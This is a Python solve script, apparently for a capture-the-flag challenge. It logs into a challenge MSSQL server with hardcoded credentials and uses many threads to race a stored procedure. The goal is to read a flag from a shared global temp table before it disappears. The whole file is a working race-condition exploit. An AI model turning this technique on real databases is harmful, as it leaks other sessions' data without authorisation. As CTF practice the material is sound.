#!/usr/bin/env python3
import queue
import re
import sys
import threading
import time

import pymssql

HOST = "challenges.ringzer0ctf.com"
PORT = 10363
USER = "worker"
PASSWORD = "NorthSec2023!"
DB = "god"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_{}\-]+")


def connect(timeout=3):
    return pymssql.connect(server=HOST, port=PORT, user=USER, password=PASSWORD, database=DB, login_timeout=5, timeout=timeout, autocommit=True)


def exec_worker(stop, stats):
    conn = connect(timeout=3)
    cur = conn.cursor()
    while not stop.is_set():
        try:
            cur.execute("exec dbo.createTempTable")
            stats["exec_ok"] += 1
        except Exception:
            stats["exec_err"] += 1
            try:
                conn.close()
            except Exception:
                pass
            try:
                conn = connect(timeout=3)
                cur = conn.cursor()
            except Exception:
                time.sleep(0.02)
    try:
        conn.close()
    except Exception:
        pass


def read_worker(stop, out, stats, hold_ms):
    conn = connect(timeout=2)
    cur = conn.cursor()
    while not stop.is_set():
        try:
            cur.execute(
                "set lock_timeout 20; "
                "begin tran; "
                "select flag from tempdb..##temp with (holdlock, tablockx); "
                f"waitfor delay '00:00:00.{hold_ms:03d}'; "
                "commit"
            )
            rows = cur.fetchall()
            stats["read_ok"] += 1
            for row in rows:
                val = str(row[0])
                print(f"CAUGHT {val}", flush=True)
                m = FLAG_RE.search(val)
                if m:
                    out.put(m.group(0))
                    stop.set()
                    return
        except Exception:
            stats["read_err"] += 1
            try:
                conn.rollback()
            except Exception:
                pass
    try:
        conn.close()
    except Exception:
        pass


def main():
    seconds = int(sys.argv[1]) if len(sys.argv) > 1 else 60
    exec_threads = int(sys.argv[2]) if len(sys.argv) > 2 else 4
    read_threads = int(sys.argv[3]) if len(sys.argv) > 3 else 16
    hold_ms = int(sys.argv[4]) if len(sys.argv) > 4 else 100
    stop = threading.Event()
    out = queue.Queue()
    stats = {"exec_ok": 0, "exec_err": 0, "read_ok": 0, "read_err": 0}
    threads = []
    for _ in range(exec_threads):
        threads.append(threading.Thread(target=exec_worker, args=(stop, stats), daemon=True))
    for _ in range(read_threads):
        threads.append(threading.Thread(target=read_worker, args=(stop, out, stats, hold_ms), daemon=True))
    for t in threads:
        t.start()
    deadline = time.time() + seconds
    last = time.time()
    while time.time() < deadline and not stop.is_set():
        time.sleep(1)
        if time.time() - last >= 5:
            print("STATS " + " ".join(f"{k}={v}" for k, v in stats.items()), flush=True)
            last = time.time()
    stop.set()
    for t in threads:
        t.join(timeout=1)
    if not out.empty():
        print(f"FLAG {out.get()}")
        return 0
    print("NO_FLAG " + " ".join(f"{k}={v}" for k, v in stats.items()))
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
